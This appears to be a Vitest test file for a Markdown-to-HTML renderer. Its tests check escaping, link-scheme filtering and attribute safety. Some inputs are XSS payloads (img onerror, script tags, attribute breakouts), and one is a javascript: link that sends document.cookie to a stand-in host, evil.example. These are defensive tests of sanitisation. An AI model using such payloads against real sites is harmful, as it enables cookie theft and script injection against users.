// SPDX-License-Identifier: MIT
/** The renderer, in the plain Node environment: no DOM is needed to turn Markdown into HTML. */
import { describe, expect, it } from "vitest";
import { markdownParser, renderMarkdown, renderMarkdownToHtml } from "../src/index.js";

describe("renderMarkdownToHtml", () => {
  it("renders a plain paragraph", () => {
    expect(renderMarkdownToHtml("hello world")).toBe("<p>hello world</p>");
  });

  it("renders bold, italic, strikethrough and inline code", () => {
    expect(renderMarkdownToHtml("**bold**")).toBe("<p><strong>bold</strong></p>");
    expect(renderMarkdownToHtml("*italic*")).toBe("<p><em>italic</em></p>");
    expect(renderMarkdownToHtml("~~gone~~")).toBe("<p><s>gone</s></p>");
    expect(renderMarkdownToHtml("`code`")).toBe("<p><code>code</code></p>");
  });

  it("passes underline tags through", () => {
    expect(renderMarkdownToHtml("<u>underlined</u>")).toBe("<p><u>underlined</u></p>");
  });

  it("renders <br>, <br/> and <br /> as line breaks", () => {
    expect(renderMarkdownToHtml("one<br>two")).toBe("<p>one<br>two</p>");
    expect(renderMarkdownToHtml("one<br/>two")).toBe("<p>one<br/>two</p>");
    expect(renderMarkdownToHtml("one<br />two")).toBe("<p>one<br />two</p>");
    expect(renderMarkdownToHtml("one<BR>two")).toBe("<p>one<BR>two</p>");
  });

  it("renders <br> inside a table cell, the way to force a line break in one", () => {
    expect(renderMarkdownToHtml("| a<br>b | c |\n| --- | --- |\n| 1 | 2 |")).toBe(
      "<table><thead><tr><th>a<br>b</th><th>c</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>",
    );
  });

  it("escapes other raw HTML instead of trusting it as markup", () => {
    const html = renderMarkdownToHtml("<img src=x onerror=alert(1)>");
    expect(html).not.toContain("<img");
    expect(html).toContain("&lt;img");
    expect(renderMarkdownToHtml('<u onclick="x()">a</u>')).not.toContain("<u ");
    expect(renderMarkdownToHtml('<br class="x">')).not.toContain("<br ");
  });

  it("renders headings, in both spellings", () => {
    expect(renderMarkdownToHtml("# Title")).toBe("<h1>Title</h1>");
    expect(renderMarkdownToHtml("### Sub")).toBe("<h3>Sub</h3>");
    expect(renderMarkdownToHtml("Title\n=====")).toBe("<h1>Title\n</h1>");
    expect(renderMarkdownToHtml("Sub\n---")).toBe("<h2>Sub\n</h2>");
  });

  it("renders a link with an escaped href", () => {
    expect(renderMarkdownToHtml("[go](https://example.com)")).toBe('<p><a href="https://example.com">go</a></p>');
  });

  it("never lets a quote in the address break out of the href attribute", () => {
    const html = renderMarkdownToHtml('[Click](https://evil.example"onmouseover="alert(1))');
    expect(html).not.toContain('onmouseover="');
  });

  it("never renders a javascript: address, or any other that is not http or https, as a real href", () => {
    const html = renderMarkdownToHtml("[click me](javascript:fetch('https://evil.example/steal?c='+document.cookie))");
    expect(html).not.toContain('href="javascript:');
    expect(html).toContain('href="#"');
    for (const href of ["JAVASCRIPT:alert(1)", "data:text/html,x", "vbscript:x", "file:///etc/passwd", "//evil.example/x", "HTTPS://example.com"]) {
      expect(renderMarkdownToHtml(`[x](<${href}>)`)).toBe('<p><a href="#">x</a></p>');
    }
  });

  it("allows a plain http:// link, not only https://", () => {
    expect(renderMarkdownToHtml("[go](http://example.com)")).toBe('<p><a href="http://example.com">go</a></p>');
  });

  it("opens outbound links in a new tab only when asked", () => {
    expect(renderMarkdownToHtml("[go](https://example.com) https://example.org [x](javascript:1)", { externalLinks: true })).toBe(
      '<p><a href="https://example.com" target="_blank" rel="noopener noreferrer">go</a> ' +
        '<a href="https://example.org" target="_blank" rel="noopener noreferrer">https://example.org</a> <a href="#">x</a></p>',
    );
  });

  it("renders a block quote", () => {
    expect(renderMarkdownToHtml("> quoted text")).toBe("<blockquote><p>quoted text</p></blockquote>");
  });

  it("renders bullet and ordered lists, each item wrapping its paragraph", () => {
    expect(renderMarkdownToHtml("- one\n- two")).toBe("<ul><li><p>one</p></li>\n<li><p>two</p></li></ul>");
    expect(renderMarkdownToHtml("1. one\n2. two")).toBe("<ol><li><p>one</p></li>\n<li><p>two</p></li></ol>");
  });

  it("starts an ordered list at the number its first item is written with", () => {
    expect(renderMarkdownToHtml("3. three\n4. four")).toBe('<ol start="3"><li><p>three</p></li>\n<li><p>four</p></li></ol>');
    expect(renderMarkdownToHtml("0. zero\n1. one")).toContain('<ol start="0">');
    expect(renderMarkdownToHtml("7) seven\n8) eight")).toContain('<ol start="7">');
    expect(renderMarkdownToHtml("5. five", { lineAttribute: true })).toBe('<ol start="5" data-md-line="1" data-md-line-end="1"><li data-md-line="1" data-md-line-end="1"><p data-md-line="1" data-md-line-end="1">five</p></li></ol>');
    // A nested list keeps its own number, and a later item's number changes nothing.
    const nested = renderMarkdownToHtml("1. one\n   4. inner\n9. two");
    expect(nested.startsWith("<ol><li><p>one</p>")).toBe(true);
    expect(nested.match(/<ol[^>]*>/g)).toEqual(["<ol>", '<ol start="4">']);
  });

  it("writes a list's start as a plain integer, whatever the marker holds", () => {
    expect(renderMarkdownToHtml("007. bond")).toContain('<ol start="7">');
    expect(renderMarkdownToHtml("999999999. last")).toContain('<ol start="999999999">');
    // Ten digits is no list marker at all, so nothing longer can reach the attribute.
    expect(renderMarkdownToHtml("1234567890. not a list")).toBe("<p>1234567890. not a list</p>");
    for (const html of [renderMarkdownToHtml("2. a"), renderMarkdownToHtml('2." onclick="x\n3. b'), renderMarkdownToHtml("٣. three")]) {
      for (const match of html.matchAll(/<ol([^>]*)>/g)) expect(match[1]).toMatch(/^( start="\d{1,9}")?$/);
    }
  });

  it("renders a task list item as a disabled checkbox", () => {
    expect(renderMarkdownToHtml("- [x] done")).toBe('<ul><li><input type="checkbox" disabled checked> done</li></ul>');
    expect(renderMarkdownToHtml("- [ ] todo")).toBe('<ul><li><input type="checkbox" disabled> todo</li></ul>');
  });

  describe("a task checkbox under lineAttribute", () => {
    const DOC = "intro\n\n- [ ] first\n- [x] second\n  - [X] nested\n\n1. [ ] numbered\n\n> - [ ] quoted";

    it("names the source line of each marker, still disabled until a view enables it", () => {
      const html = renderMarkdownToHtml(DOC, { lineAttribute: true });
      expect(html).toContain('<input type="checkbox" disabled data-md-task="3">');
      expect(html).toContain('<input type="checkbox" disabled data-md-task="4" checked>');
      expect(html).toContain('<input type="checkbox" disabled data-md-task="5" checked>');
      expect(html).toContain('<input type="checkbox" disabled data-md-task="7">');
      expect(html).toContain('<input type="checkbox" disabled data-md-task="9">');
    });

    it("adds nothing without lineAttribute", () => {
      expect(renderMarkdownToHtml(DOC)).not.toContain("data-md-task");
    });

    it("carries only integers, whatever the item says", () => {
      const html = renderMarkdownToHtml('- [ ] "><img src=x onerror=alert(1)>', { lineAttribute: true });
      expect(html).toContain('data-md-task="1"');
      expect(html).not.toMatch(/<img/);
    });

    it("does not mistake a bracket pair in a code fence or in plain text for a task", () => {
      const html = renderMarkdownToHtml("```\n- [ ] code\n```\n\ntext [ ] here", { lineAttribute: true });
      expect(html).not.toContain("data-md-task");
    });
  });

  describe("a checkbox at the start of a table cell", () => {
    const TABLE = "| # | Done | Note |\n| --- | --- | --- |\n| 1 | [ ] | a |\n| 2 | [x] Shipped **ok** | b |\n| 3 | [X] | [ ] later |\n";

    it("draws a disabled box for [ ], [x] and [X], and renders the rest of the cell after it", () => {
      const html = renderMarkdownToHtml(TABLE);
      expect(html).toContain('<td><input type="checkbox" disabled></td>');
      expect(html).toContain('<td><input type="checkbox" disabled checked> Shipped <strong>ok</strong></td>');
      expect(html).toContain('<td><input type="checkbox" disabled checked></td><td><input type="checkbox" disabled> later</td>');
      expect(html).not.toContain("data-md-task");
    });

    it("names the row's source line under lineAttribute; the column is the enclosing cell's data-md-cell", () => {
      const html = renderMarkdownToHtml(`intro\n\n${TABLE}`, { lineAttribute: true });
      expect(html).toContain('<tr data-md-row="5"><td data-md-cell="0">1</td><td data-md-cell="1"><input type="checkbox" disabled data-md-task="5"></td>');
      expect(html).toContain('<td data-md-cell="1"><input type="checkbox" disabled data-md-task="6" checked> Shipped');
      expect(html).toContain('<td data-md-cell="2"><input type="checkbox" disabled data-md-task="7"> later</td>');
    });

    it("draws a box in a header cell too", () => {
      expect(renderMarkdownToHtml("| [x] |\n| --- |")).toBe('<table><thead><tr><th><input type="checkbox" disabled checked></th></tr></thead></table>');
    });

    it("leaves a link, a reference, a glued bracket, an escape, code and a box later in the cell as written", () => {
      const html = renderMarkdownToHtml(
        "| a | b | c | d | e | f |\n| --- | --- | --- | --- | --- | --- |\n| [x](https://e.example) | [x][r] | [x]glued | \\[ ] | `[ ]` | done [ ] |\n\n[r]: https://r.example",
        { lineAttribute: true },
      );
      expect(html).not.toContain("<input");
      expect(html).toContain('<a href="https://e.example"');
      expect(html).toContain("[x]glued");
      expect(html).toContain("<code>[ ]</code>");
      expect(html).toContain("done [ ]");
    });

    it("carries only integers, whatever the cell says", () => {
      const html = renderMarkdownToHtml('| a |\n| --- |\n| [ ] "><img src=x onerror=alert(1)> |', { lineAttribute: true });
      expect(html).toContain('<input type="checkbox" disabled data-md-task="3">');
      expect(html).not.toMatch(/<img/);
    });
  });

  it("renders a fenced code block without its fence lines or the blank lines around it", () => {
    expect(renderMarkdownToHtml("```\nconst x = 1;\n```")).toBe("<pre><code>const x = 1;</code></pre>");
  });

  it("renders a table as a real <table>, its header row in <thead>", () => {
    expect(renderMarkdownToHtml("| A | B |\n| --- | --- |\n| 1 | 2 |")).toBe(
      "<table><thead><tr><th>A</th><th>B</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>",
    );
  });

  // The parser writes no cell node for an empty cell, only the pipes around
  // it, so a row built from cell nodes would drop every blank cell and shift
  // the rest left.
  it("renders every blank table cell as its own empty cell", () => {
    const source = [
      "| | **PROVIDER: Northwind Tools Ltd** | **CUSTOMER: Lakeside Press Ltd** |",
      "| :--- | :--- | :--- |",
      "| **Signature** | | |",
      "| **Print Name** | Ada Okafor | Ben Ruiz |",
      "| **Date** | | |",
    ].join("\n");
    expect(renderMarkdownToHtml(source)).toBe(
      "<table>" +
        "<thead><tr><th></th><th><strong>PROVIDER: Northwind Tools Ltd</strong></th>" +
        "<th><strong>CUSTOMER: Lakeside Press Ltd</strong></th></tr></thead>" +
        "<tbody>" +
        "<tr><td><strong>Signature</strong></td><td></td><td></td></tr>" +
        "<tr><td><strong>Print Name</strong></td><td>Ada Okafor</td><td>Ben Ruiz</td></tr>" +
        "<tr><td><strong>Date</strong></td><td></td><td></td></tr>" +
        "</tbody></table>",
    );
  });

  it("keeps a leading blank header cell in column 1 instead of shifting the row left", () => {
    expect(renderMarkdownToHtml("| | B |\n| --- | --- |\n| 1 | 2 |")).toBe(
      "<table><thead><tr><th></th><th>B</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>",
    );
  });

  it("pads a body row shorter than the header out to the header's column count", () => {
    expect(renderMarkdownToHtml("| A | B | C |\n| --- | --- | --- |\n| 1 |")).toBe(
      "<table><thead><tr><th>A</th><th>B</th><th>C</th></tr></thead>" + "<tbody><tr><td>1</td><td></td><td></td></tr></tbody></table>",
    );
  });

  it("keeps a body row with more cells than the header instead of dropping the extra", () => {
    expect(renderMarkdownToHtml("| A | B |\n| --- | --- |\n| 1 | 2 | 3 |")).toBe(
      "<table><thead><tr><th>A</th><th>B</th></tr></thead>" + "<tbody><tr><td>1</td><td>2</td><td>3</td></tr></tbody></table>",
    );
  });

  it("renders a table written without outer pipes", () => {
    expect(renderMarkdownToHtml("a | b\n--- | ---\n1 | 2")).toBe(
      "<table><thead><tr><th>a</th><th>b</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>",
    );
  });

  it("keeps an escaped pipe inside one cell instead of splitting on it", () => {
    expect(renderMarkdownToHtml("| a \\| b | c |\n| --- | --- |\n| x | y |")).toBe(
      "<table><thead><tr><th>a | b</th><th>c</th></tr></thead><tbody><tr><td>x</td><td>y</td></tr></tbody></table>",
    );
  });

  it("makes no extra last cell out of the space after a row's closing pipe", () => {
    expect(renderMarkdownToHtml("| a | b | \n| --- | --- |\n| 1 | 2 |\t")).toBe(
      "<table><thead><tr><th>a</th><th>b</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table>",
    );
  });

  it("renders nested emphasis inside a link label", () => {
    expect(renderMarkdownToHtml("[**bold link**](https://example.com)")).toBe('<p><a href="https://example.com"><strong>bold link</strong></a></p>');
  });

  it("escapes stray angle brackets and ampersands in plain text", () => {
    expect(renderMarkdownToHtml("a < b & c > d")).toBe("<p>a &lt; b &amp; c &gt; d</p>");
  });

  it("escapes a character written with a backslash like any other", () => {
    expect(renderMarkdownToHtml('\\<script>alert(1)\\</script> \\& \\" \\*not em\\*')).toBe(
      "<p>&lt;script&gt;alert(1)&lt;/script&gt; &amp; &quot; *not em*</p>",
    );
  });

  it("keeps the ~ and ^ of a subscript or superscript: neither is drawn, so both read as written", () => {
    expect(renderMarkdownToHtml("H~2~O and x^2^ and ~~gone~~")).toBe("<p>H~2~O and x^2^ and <s>gone</s></p>");
    expect(renderMarkdownToHtml("a ~ b ~ c, 2^10 = 1024")).toBe("<p>a ~ b ~ c, 2^10 = 1024</p>");
    expect(renderMarkdownToHtml("# E = mc^2^\n\n| CO~2~ |\n| --- |\n| x^<b>^ |")).toBe(
      "<h1>E = mc^2^</h1>\n\n<table><thead><tr><th>CO~2~</th></tr></thead><tbody><tr><td>x^&lt;b&gt;^</td></tr></tbody></table>",
    );
    expect(renderMarkdownToHtml("**n^th^** and `x^2^`")).toBe("<p><strong>n^th^</strong> and <code>x^2^</code></p>");
  });

  it("shows a character reference as it was written", () => {
    expect(renderMarkdownToHtml("&lt;script&gt; &amp; &#60;img&#62; &copy;")).toBe("<p>&amp;lt;script&amp;gt; &amp;amp; &amp;#60;img&amp;#62; &amp;copy;</p>");
  });
});

// A bare address is the visible text itself: it must never be dropped as if
// it were the hidden half of a bracketed link.
describe("bare links", () => {
  it("renders a bare https:// address as a real link", () => {
    expect(renderMarkdownToHtml("See https://example.com for details")).toBe(
      '<p>See <a href="https://example.com">https://example.com</a> for details</p>',
    );
  });

  it("renders the angle-bracket form as a link, without showing its brackets", () => {
    expect(renderMarkdownToHtml("go <https://example.com> now")).toBe('<p>go <a href="https://example.com">https://example.com</a> now</p>');
  });

  it("keeps a bare email address as plain text: not a guessed mailto:, not a dead link", () => {
    expect(renderMarkdownToHtml("Mail me at bob@example.com ok")).toBe("<p>Mail me at bob@example.com ok</p>");
  });

  it("keeps a bare www. host and an angle-bracketed mailto: as plain text too", () => {
    expect(renderMarkdownToHtml("visit www.example.com now")).toBe("<p>visit www.example.com now</p>");
    expect(renderMarkdownToHtml("<mailto:bob@example.com>")).toBe("<p>mailto:bob@example.com</p>");
    expect(renderMarkdownToHtml("<javascript:alert(1)>")).not.toContain("<a");
  });

  it("hides the address half of a bracketed link", () => {
    expect(renderMarkdownToHtml("[go](https://example.com) tail")).toBe('<p><a href="https://example.com">go</a> tail</p>');
  });

  it("escapes the address in both the href and the visible text", () => {
    expect(renderMarkdownToHtml("See https://example.com/?a=1&b=2 x")).toBe(
      '<p>See <a href="https://example.com/?a=1&amp;b=2">https://example.com/?a=1&amp;b=2</a> x</p>',
    );
  });

  it("leaves an address inside code untouched: no anchor in a fenced block or inline code", () => {
    expect(renderMarkdownToHtml("```\nhttps://example.com\n```")).toBe("<pre><code>https://example.com</code></pre>");
    expect(renderMarkdownToHtml("a `https://example.com` b")).toBe("<p>a <code>https://example.com</code> b</p>");
  });
});

describe("reference-style links and other schemes", () => {
  it("reads a [text] or [text][ref] with no destination as written, brackets kept", () => {
    expect(renderMarkdownToHtml("[text] and [text][ref]")).toBe("<p>[text] and [text][ref]</p>");
    expect(renderMarkdownToHtml('[a][<img src=x onerror=alert(1)>] [b]["><script>]')).toBe(
      "<p>[a][&lt;img src=x onerror=alert(1)&gt;] [b][&quot;&gt;&lt;script&gt;]</p>",
    );
    expect(renderMarkdownToHtml("> [!NOTE] Title")).toBe("<blockquote><p>[!NOTE] Title</p></blockquote>");
  });

  it("shows a reference definition as written too, in a paragraph of its own", () => {
    expect(renderMarkdownToHtml('See [the report][r].\n\n[r]: https://r.example/q3 "Q3 report"\n\nAfter.')).toBe(
      '<p>See [the report][r].</p>\n\n<p>[r]: <a href="https://r.example/q3">https://r.example/q3</a> &quot;Q3 report&quot;</p>\n\n<p>After.</p>',
    );
    // Nothing of it is dropped, and no text is left outside a block.
    const html = renderMarkdownToHtml("[a]: <https://a.example> 'One'\n[b]: /local/path\n[c]: javascript:alert(1)", { lineAttribute: true });
    expect(html).toBe(
      '<p data-md-line="1" data-md-line-end="1">[a]: &lt;https://a.example&gt; &#39;One&#39;</p>\n' +
        '<p data-md-line="2" data-md-line-end="2">[b]: /local/path</p>\n' +
        '<p data-md-line="3" data-md-line-end="3">[c]: javascript:alert(1)</p>',
    );
    expect(html).not.toContain("<a");
  });

  it("escapes a reference definition, and keeps a quote's marks out of one that runs on", () => {
    expect(renderMarkdownToHtml('[x"><img src=x onerror=alert(1)>]: https://e.example/"onmouseover="alert(2) "<script>"')).not.toMatch(/<img|<script|"onmouseover/);
    expect(renderMarkdownToHtml('> [r]: https://r.example\n>   "Title"')).toMatch(
      /^<blockquote><p>\[r\]: <a href="https:\/\/r\.example">https:\/\/r\.example<\/a>\n +&quot;Title&quot;<\/p><\/blockquote>$/,
    );
  });

  it("draws a host id link as text with a fixed title and no address", () => {
    expect(renderMarkdownToHtml("[Q3 Roadmap](mica://doc/aBc-123_XYZ)")).toBe(
      '<p><span class="link-unresolved" title="This link opens only in the app it was written in">Q3 Roadmap</span></p>',
    );
    expect(renderMarkdownToHtml('[x](<mica://doc/a" onclick="x#s>)')).toBe(
      '<p><span class="link-unresolved" title="This link opens only in the app it was written in">x</span></p>',
    );
    // A destination that cannot be one is no link at all: its text, escaped.
    expect(renderMarkdownToHtml('[x](<mica://doc/a"><img src=x>#s>)')).toBe("<p>[x](mica://doc/a&quot;&lt;img src=x&gt;#s&gt;)</p>");
  });

  it("takes a destination written in angle brackets without the brackets, through the same address check", () => {
    expect(renderMarkdownToHtml("[x](<https://example.com/a b>)")).toBe('<p><a href="https://example.com/a b">x</a></p>');
    expect(renderMarkdownToHtml("[x](<https://example.com/a>)", { externalLinks: true })).toBe(
      '<p><a href="https://example.com/a" target="_blank" rel="noopener noreferrer">x</a></p>',
    );
    expect(renderMarkdownToHtml("[see](<#install>)", { fragmentLinks: true })).toBe('<p><a href="#install" class="section-link-reading">see</a></p>');
    // What the check refuses stays refused, and nothing leaves the attribute.
    for (const refused of ["javascript:alert(1)", "JAVASCRIPT:alert(1)", "data:text/html,x", " https://example.com", "//example.com/x", "notes/plan.md", "mica://other/x"]) {
      expect(renderMarkdownToHtml(`[x](<${refused}>)`), refused).toBe('<p><a href="#">x</a></p>');
    }
    expect(renderMarkdownToHtml('[x](<https://example.com/" onclick="alert(1)>)')).toBe('<p><a href="https://example.com/&quot; onclick=&quot;alert(1)">x</a></p>');
  });

  it("makes any other mica:// address an inert link", () => {
    expect(renderMarkdownToHtml("[x](mica://other/x)")).toBe('<p><a href="#">x</a></p>');
    expect(renderMarkdownToHtml("[x](mica://other/x/y)")).toBe('<p><a href="#">x</a></p>');
  });
});

describe("same-document section links (fragmentLinks)", () => {
  it("keeps a #section href only when asked, and never opens it in a new tab", () => {
    expect(renderMarkdownToHtml("[see](#install)")).toBe('<p><a href="#">see</a></p>');
    expect(renderMarkdownToHtml("[see](#install)", { fragmentLinks: true })).toBe('<p><a href="#install" class="section-link-reading">see</a></p>');
    expect(renderMarkdownToHtml("[see](#install)", { fragmentLinks: true, externalLinks: true })).toBe(
      '<p><a href="#install" class="section-link-reading">see</a></p>',
    );
  });

  it("keeps code-block, non-ASCII and percent-encoded fragments", () => {
    expect(renderMarkdownToHtml("[x](#install/code-2)", { fragmentLinks: true })).toContain('href="#install/code-2"');
    expect(renderMarkdownToHtml("[x](#résumé)", { fragmentLinks: true })).toContain('href="#résumé"');
    expect(renderMarkdownToHtml("[x](#r%C3%A9sum%C3%A9)", { fragmentLinks: true })).toContain('href="#r%C3%A9sum%C3%A9"');
  });

  // The anchored pattern is the whole control: anything that is not a plain
  // fragment falls through to the http(s) check, which makes it inert.
  it.each([
    ["#javascript:alert(1)"],
    ["javascript:alert(1)#install"],
    ['#a"onmouseover="alert(1)'],
    ["<#a b>"],
    ["#"],
    ["#a.b"],
    [`#${"x".repeat(257)}`],
    ["//evil.example/#x"],
    ["/d/other#install"],
  ])("%s stays an inert # anchor", (href) => {
    const html = renderMarkdownToHtml(`[x](${href})`, { fragmentLinks: true });
    expect(html).toBe('<p><a href="#">x</a></p>');
  });

  it("lets an http(s) link through unchanged under the option", () => {
    expect(renderMarkdownToHtml("[x](https://example.com/#a)", { fragmentLinks: true })).toBe('<p><a href="https://example.com/#a">x</a></p>');
  });

  it("applies to one render only", () => {
    renderMarkdownToHtml("[x](#a)", { fragmentLinks: true });
    expect(renderMarkdownToHtml("[x](#a)")).toBe('<p><a href="#">x</a></p>');
  });
});

describe("source lines (lineAttribute)", () => {
  const DOC = [
    "# Title", // 1
    "", // 2
    "First para", // 3
    "", // 4
    "- one", // 5
    "- two", // 6
    "  - nested", // 7
    "", // 8
    "```js", // 9
    "code()", // 10
    "```", // 11
    "", // 12
    "> quoted", // 13
    "", // 14
    "| a | b |", // 15
    "| --- | --- |", // 16
    "| 1 | 2 |", // 17
    "", // 18
    "---", // 19
  ].join("\n");

  // The option is off by default so that output which leaves the app, a copy
  // or a print, carries none of a view's bookkeeping.
  it("writes nothing by default", () => {
    expect(renderMarkdownToHtml(DOC)).not.toContain("data-md-line");
    expect(renderMarkdownToHtml(DOC)).not.toMatch(/data-md-(?:row|cell)/);
    expect(renderMarkdownToHtml("# Title\n\nbody")).toBe("<h1>Title</h1>\n\n<p>body</p>");
  });

  it("gives every block element its inclusive 1-based span of source lines", () => {
    const html = renderMarkdownToHtml(DOC, { lineAttribute: true });
    expect(html).toContain('<h1 data-md-line="1" data-md-line-end="1">Title</h1>');
    expect(html).toContain('<p data-md-line="3" data-md-line-end="3">First para</p>');
    expect(html).toContain('<ul data-md-line="5" data-md-line-end="7">');
    expect(html).toContain('<li data-md-line="5" data-md-line-end="5">');
    expect(html).toContain('<pre data-md-line="9" data-md-line-end="11">');
    expect(html).toContain('<blockquote data-md-line="13" data-md-line-end="13">');
    expect(html).toContain('<table data-md-line="15" data-md-line-end="17">');
    expect(html).toContain('<hr data-md-line="19" data-md-line-end="19">');
  });

  it("spans an outer list item across the nested list it holds", () => {
    const html = renderMarkdownToHtml(DOC, { lineAttribute: true });
    expect(html).toContain('<li data-md-line="6" data-md-line-end="7">');
    expect(html).toContain('<ul data-md-line="7" data-md-line-end="7">');
    expect(html).toContain('<li data-md-line="7" data-md-line-end="7">');
  });

  // The end line is what lets the last block in a document be measured: no
  // block follows it whose start could bound it.
  it("spans a trailing block of several lines to its own last line", () => {
    const html = renderMarkdownToHtml("intro\n\n```\na\nb\nc\n```", { lineAttribute: true });
    expect(html).toContain('<pre data-md-line="3" data-md-line-end="7">');
  });

  it("gives each table row its source line and each cell its column", () => {
    const html = renderMarkdownToHtml(DOC, { lineAttribute: true });
    expect(html).toContain('<tr data-md-row="15"><th data-md-cell="0">a</th><th data-md-cell="1">b</th></tr>');
    expect(html).toContain('<tr data-md-row="17"><td data-md-cell="0">1</td><td data-md-cell="1">2</td></tr>');
  });

  it("never writes anything but digits in these attributes", () => {
    // The values come from offsets, never from document text, so no content
    // can reach them. This document tries anyway.
    const hostile = '# "><script>alert(1)</script>\n\n- [x] `a` **b**\n\n| "><img src=x onerror=alert(1)> | b |\n|---|---|\n| " data-md-cell="x | 2 |\n';
    const html = renderMarkdownToHtml(hostile, { lineAttribute: true });
    expect(html).not.toContain("<script>");
    expect(html).not.toContain("<img");
    for (const match of html.matchAll(/data-md-(?:line|line-end|row)="([^"]*)"/g)) {
      expect(match[1]).toMatch(/^[1-9][0-9]*$/);
    }
    const cells = [...html.matchAll(/ data-md-cell="([^"]*)"/g)].map((match) => match[1]);
    expect(cells).toEqual(["0", "1", "0", "1"]);
  });

  it("applies to one render only, even after a render that threw", () => {
    expect(renderMarkdownToHtml(DOC, { lineAttribute: true })).toContain("data-md-line");
    expect(renderMarkdownToHtml(DOC)).not.toContain("data-md-line");
    const shared = markdownParser();
    const parse = shared.parse;
    try {
      shared.parse = () => {
        throw new Error("boom");
      };
      expect(() => renderMarkdownToHtml("x", { lineAttribute: true, images: (src) => src })).toThrow("boom");
    } finally {
      shared.parse = parse;
    }
    expect(renderMarkdownToHtml("x\n\n![a](https://example.com/a.png)")).toBe("<p>x</p>\n\n<p>a</p>");
  });
});

describe("tableAlign", () => {
  const source = "| Label | Left | Centre | Right |\n|---|:---|:---:|---:|\n| a | b | c | d |";

  it("puts each column's stated alignment on its cells as an align-* class", () => {
    expect(renderMarkdownToHtml(source, { tableAlign: true })).toBe(
      '<table><thead><tr><th>Label</th><th class="align-left">Left</th><th class="align-center">Centre</th>' +
        '<th class="align-right">Right</th></tr></thead><tbody><tr><td>a</td><td class="align-left">b</td>' +
        '<td class="align-center">c</td><td class="align-right">d</td></tr></tbody></table>',
    );
  });

  it("leaves the default render unchanged", () => {
    const plain =
      "<table><thead><tr><th>Label</th><th>Left</th><th>Centre</th><th>Right</th></tr></thead>" +
      "<tbody><tr><td>a</td><td>b</td><td>c</td><td>d</td></tr></tbody></table>";
    expect(renderMarkdownToHtml(source)).toBe(plain);
    expect(renderMarkdownToHtml(source, { tableAlign: false })).toBe(plain);
  });

  // The class is chosen from a closed set by the delimiter row's colons, so
  // a document cannot put anything of its own into the attribute.
  it("never puts document text in the class attribute", () => {
    const html = renderMarkdownToHtml('| a" onmouseover="x | b |\n|---:|:-:|\n| "><img src=x> | c |', { tableAlign: true });
    for (const match of html.matchAll(/class="([^"]*)"/g)) {
      expect(match[1]).toMatch(/^align-(left|center|right)$/);
    }
  });

  it("applies to one render only", () => {
    renderMarkdownToHtml(source, { tableAlign: true });
    expect(renderMarkdownToHtml(source)).not.toContain("class=");
  });
});

describe("tableWidths and tableScroll", () => {
  const wide = `| Name | Notes |\n| ${"-".repeat(18)} | ${"-".repeat(54)} |\n| a | b |`;

  it("sizes columns from a wide delimiter row, as numbers only", () => {
    const html = renderMarkdownToHtml(wide, { tableWidths: true });
    expect(html).toContain('<table class="md-col-widths"><colgroup><col style="width:25%"><col style="width:75%"></colgroup>');
    expect(renderMarkdownToHtml(wide)).not.toContain("colgroup");
    for (const match of html.matchAll(/style="([^"]*)"/g)) {
      expect(match[1]).toMatch(/^width:[0-9.]+%$/);
    }
  });

  it("sizes nothing for an ordinary table", () => {
    expect(renderMarkdownToHtml("| A | B |\n| --- | ---------- |\n| 1 | 2 |", { tableWidths: true })).not.toContain("colgroup");
  });

  it("wraps a table in a scroller that carries its source lines", () => {
    expect(renderMarkdownToHtml("| A |\n| --- |\n| 1 |", { tableScroll: true, lineAttribute: true })).toBe(
      '<div class="md-table-scroll" data-md-line="1" data-md-line-end="3"><table><thead><tr data-md-row="1"><th data-md-cell="0">A</th></tr></thead>' +
        '<tbody><tr data-md-row="3"><td data-md-cell="0">1</td></tr></tbody></table></div>',
    );
  });
});

describe("edge cases that matter in print", () => {
  // A bullet list may interrupt a paragraph, so this is a list.
  it("renders a bullet list directly after a paragraph line as a list", () => {
    expect(renderMarkdownToHtml("**Confirmed**\n- one\n- two")).toBe("<p><strong>Confirmed</strong></p>\n<ul><li><p>one</p></li>\n<li><p>two</p></li></ul>");
  });

  it("renders an ordered list starting at 1 directly after a paragraph line as a list", () => {
    expect(renderMarkdownToHtml("Steps\n1. one\n2. two")).toBe("<p>Steps</p>\n<ol><li><p>one</p></li>\n<li><p>two</p></li></ol>");
  });

  it("adds no empty column for trailing spaces after a data row's closing pipe", () => {
    const html = renderMarkdownToHtml("| a | b |\n|---|---:|\n| 0.0% | 1 |  ");
    expect(html.match(/<td/g)).toHaveLength(2);
  });
});

// An HTML comment is a note to whoever edits the source, so it is not drawn.
describe("HTML comments", () => {
  it("hides an inline comment and keeps the text around it", () => {
    expect(renderMarkdownToHtml("Hello <!-- a note --> world")).toBe("<p>Hello  world</p>");
  });

  it("hides an inline comment that spans a line break", () => {
    expect(renderMarkdownToHtml("one <!-- a\nnote --> two")).toBe("<p>one  two</p>");
  });

  it("hides a comment on its own line, drawing no block at all", () => {
    expect(renderMarkdownToHtml("Before\n\n<!-- a note -->\n\nAfter")).toBe("<p>Before</p>\n\n\n\n<p>After</p>");
  });

  it("hides a comment block of several lines, headings and all", () => {
    const html = renderMarkdownToHtml("<!--\n# Not a heading\n- nor a list\n-->\nAfter");
    expect(html).toBe("\n<p>After</p>");
    expect(html).not.toContain("Not a heading");
  });

  it("hides a comment directly under a paragraph line", () => {
    expect(renderMarkdownToHtml("para\n<!-- note -->")).toBe("<p>para</p>\n");
  });

  it("hides a comment in a table cell and in a list item", () => {
    expect(renderMarkdownToHtml("| a | b |\n| --- | --- |\n| x <!-- c --> | y |")).toBe(
      "<table><thead><tr><th>a</th><th>b</th></tr></thead><tbody><tr><td>x</td><td>y</td></tr></tbody></table>",
    );
    expect(renderMarkdownToHtml("- item <!-- c -->\n  <!-- own line -->")).toBe("<ul><li><p>item </p>\n  </li></ul>");
  });

  it("hides the empty forms that count as complete comments", () => {
    expect(renderMarkdownToHtml("<!---->")).toBe("");
    expect(renderMarkdownToHtml("<!-->")).toBe("");
    expect(renderMarkdownToHtml("<!--->")).toBe("");
    expect(renderMarkdownToHtml("<!-- x -- y -->")).toBe("");
  });

  it("keeps the text after a comment that opens a line: escaped, as a paragraph", () => {
    expect(renderMarkdownToHtml("<!-- note --> still **shown** <b>")).toBe("<p>still **shown** &lt;b&gt;</p>");
